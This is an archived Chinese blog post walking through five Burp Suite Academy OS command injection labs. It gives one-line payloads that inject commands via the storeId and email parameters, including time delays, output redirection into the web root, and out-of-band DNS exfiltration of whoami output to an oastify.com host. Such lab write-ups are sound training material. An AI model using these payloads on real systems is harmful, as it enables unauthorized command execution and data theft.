---
title: Yakit打BurpSuite靶场—命令注入篇
author: Tajang
blog_name: Hack Your Heart
blog_url: https://h4cker.zip/
source_url: https://h4cker.zip/42184b
published_at: '2025-03-23'
archived_at: '2027-01-02'
category: 01-web-security
tags:
- 命令注入
summary: 临渊羡鱼，不如退而结网
license: 版权归原作者所有
content_hash: sha256:8ed69e07838c488ed22208388371d2a807ae9dcdcc1ae0accb52c361fc2a1e66
---

> **原文标题**：Yakit打BurpSuite靶场—命令注入篇
> **作者 / 博客**：Tajang（[Hack Your Heart](https://h4cker.zip/)）
> **原文链接**：<https://h4cker.zip/42184b>
> **发布日期**：2025-03-23 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![Yakit打BurpSuite靶场—命令注入篇](./images/01.webp)

![Blur image](./images/01.webp)

Mar 23, 2025

2 min

中文

[命令注入](/tags/%E5%91%BD%E4%BB%A4%E6%B3%A8%E5%85%A5/)

`;` 顺序执行命令，无论前一个命令是否成功。

`&` 将命令放入后台执行，不阻塞当前 Shell。

`&&` 前一条命令成功（退出码 `0`）才执行后续命令。

`||` 前一条命令失败（退出码非 `0`）才执行后续命令。

`|` 将前一个命令的输出作为后一个命令的输入。

#### Lab 1

OS command injection, simple case

```http
storeId=1;whoami
```

或

```http
storeId=1|whoami
```

#### Lab 2

Blind OS command injection with time delays

```http
email=q%40q.com||ping -c 10 127.0.0.1||
```

或

```http
email=q%40q.com||ping -c 10 127.0.0.1;
```

#### Lab 3

Blind OS command injection with output redirection

```http
email=q%40q.com||whoami>/var/www/images/yak.txt||
```

#### Lab 4

Blind OS command injection with out-of-band interaction

```http
email=q%40q.com||dig `whoami`.example.oastify.com||
```

#### Lab 5

Blind OS command injection with out-of-band data exfiltratio

```http
email=q%40q.com||dig `whoami`.example.oastify.com||
```
